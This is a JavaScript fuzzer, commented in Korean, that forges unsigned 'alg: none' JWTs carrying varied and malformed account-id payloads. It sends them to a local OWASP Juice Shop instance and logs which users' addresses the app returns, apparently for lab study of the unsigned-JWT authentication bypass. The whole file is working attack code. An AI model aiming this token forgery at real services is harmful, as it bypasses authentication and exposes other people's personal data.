// 계정 번호를 다르게 쓴 토큰을 만들어 Juice Shop에 보내고, 앱이 받아 주소를 돌려준 것만 출력한다. 실행 방법은 README.md에 있다.
const http = require("http");

const [seedText, countText] = process.argv.slice(2);
let seed = Number(seedText);
const count = Number(countText);

// mulberry32. 씨앗이 같으면 같은 토큰을 만든다.
function random(n) {
  seed = (seed + 0x6d2b79f5) | 0;
  let t = Math.imul(seed ^ (seed >>> 15), 1 | seed);
  t = (t + Math.imul(t ^ (t >>> 7), 61 | t)) ^ t;
  return ((t ^ (t >>> 14)) >>> 0) % n;
}
const pick = (list) => list[random(list.length)];
const oneIn = (n) => random(n) === 0;

// 주소가 등록된 계정
const ACCOUNTS = [1, 2, 3, 4];
// prettier-ignore
const JUNK = ["null", "1", "\"x\"", "[]", "{}", "1e400", "-0", "\"\\ud800\"", "\"\u00e9\uac00\"", "9".repeat(1100), "[".repeat(600) + "]".repeat(600), "{\"id\":3}", "{\"data\":{\"id\":2}}", "true", "0.1e-400"];
const KEYS = [
  "iat",
  "x",
  "id",
  "email",
  "__proto__",
  "constructor",
  "",
  "Data",
  "ID",
  "\\u0000",
  "toString",
  "\\ud800",
  "x\\udc00",
];
const SPACES = ["", "", "", " ", "\n", "\t", "\r\n"];

const escaped = (char) => "\\u" + char.charCodeAt(0).toString(16).padStart(4, "0");
const key = (name) => [...name].map((c) => (oneIn(8) ? escaped(c) : c)).join("");

function number(id) {
  // prettier-ignore
  return pick([`${id}`, `${id}`, `${id}`, `${id}.0`, `${id}e0`, `${id}0e-1`, `"${id}"`, `" ${id}"`, `"${id} "`, `"0${id}"`, `"+${id}"`, `"${id}.0"`, `"${escaped(String(id))}"`, `[${id}]`, `[${id},${pick(ACCOUNTS)}]`, `[[${id}]]`, `{"id":${id}}`, "null", "true", "\"x\"", "{}", "[]", `"${id}\\u0000"`]);
}

function object(pairs) {
  const space = () => pick(SPACES);
  return `{${pairs.map(([name, value]) => `${space()}"${name}"${space()}:${space()}${value}${space()}`).join(",")}}`;
}

/** 앞뒤에 다른 값을 섞는다. 같은 이름을 두 번 쓰기도 한다. */
function mixed(name, value, again) {
  const pairs = [[key(name), value()]];
  while (oneIn(2)) {
    const other = oneIn(4) ? [key(name), again()] : [pick(KEYS), pick(JUNK)];
    pairs.splice(random(pairs.length + 1), 0, other);
  }
  return object(pairs);
}

/** ab, bA, "c "는 Jackson의 이름 해시가 같다. 이어 붙인 이름도 모두 같아서, 많으면 Jackson이 거절한다. */
function namesWithTheSameHash(count) {
  const name = (i) =>
    i
      .toString(3)
      .padStart(6, "0")
      .replace(/./g, (digit) => ["ab", "bA", "c "][digit]);
  return Array.from({ length: count }, (_, i) => `"${name(i)}":1,`).join("");
}

function payload() {
  const id = () => number(pick(ACCOUNTS));
  const data = () => mixed("id", id, id);
  const text = mixed("data", data, () => (oneIn(2) ? data() : pick(JUNK)));
  const bytes = Buffer.from(oneIn(300) ? text.replace("{", "{" + namesWithTheSameHash(400)) : text);
  if (oneIn(8)) {
    bytes[random(bytes.length)] = pick([0xff, 0xc0, 0x80, 0x00, 0x20, 0x22]);
  }
  return bytes;
}

function token() {
  // 서명 없는 토큰. 이 앱이 받아 주는 취약점(Unsigned JWT)이 있어 서명 키 없이 시험할 수 있다.
  const header = pick([
    '{"typ":"JWT","alg":"none"}',
    '{"alg":"none","typ":"JWT"}',
    '{"alg":"none"}',
    '{"typ":"jwt","alg":"none"}',
  ]);
  const encode = (bytes) => (oneIn(12) ? bytes.toString("base64") : bytes.toString("base64url"));
  let middle = encode(payload());
  if (oneIn(6)) {
    middle += pick(["A", "B", "_", "=", "==", "-", "AA"]);
  }
  if (oneIn(12) && middle.length % 4) {
    // 마지막 글자의 쓰지 않는 비트만 다르다
    const last = middle.slice(-1);
    middle = middle.slice(0, -1) + String.fromCharCode(last.charCodeAt(0) + 1);
  }
  return `${encode(Buffer.from(header))}.${middle}.${oneIn(20) ? pick(["x", ".", "a.b"]) : ""}`;
}

function authorization() {
  const scheme = oneIn(4) ? pick(["bearer", "BEARER", "bEaReR", "Token", "Bearer:"]) : "Bearer";
  const space = oneIn(10) ? pick(["  ", "\t", " \t"]) : " ";
  const end = oneIn(15) ? pick([" ", " x", ",", "\t"]) : "";
  return scheme + space + (oneIn(30) ? `"${token()}"` : token()) + end;
}

function send(value) {
  return new Promise((resolve) => {
    const options = { host: "127.0.0.1", port: 3000, path: "/api/Addresss", headers: { Authorization: value } };
    http
      .get(options, (response) => {
        let body = "";
        response.on("data", (chunk) => (body += chunk));
        response.on("end", () => resolve([response.statusCode, body]));
      })
      .on("error", () => resolve([0, ""]));
  });
}

(async () => {
  const statuses = {};
  let answered = 0;
  for (let i = 0; i < count; i++) {
    const value = authorization();
    const [status, body] = await send(value);
    statuses[status] = (statuses[status] ?? 0) + 1;
    const owners = status === 200 ? [...new Set(JSON.parse(body).data.map((address) => address.UserId))].sort() : [];
    if (owners.length > 0) {
      answered++;
      // 맨 앞은 앱이 누구의 주소를 줬는지. 헤더는 끝의 공백까지 남도록 JSON 문자열로 적는다.
      console.log(`${owners.join("+")} ${JSON.stringify(value)}`);
    }
  }
  console.error(JSON.stringify({ seed: Number(seedText), sent: count, answered, statuses }));
})();
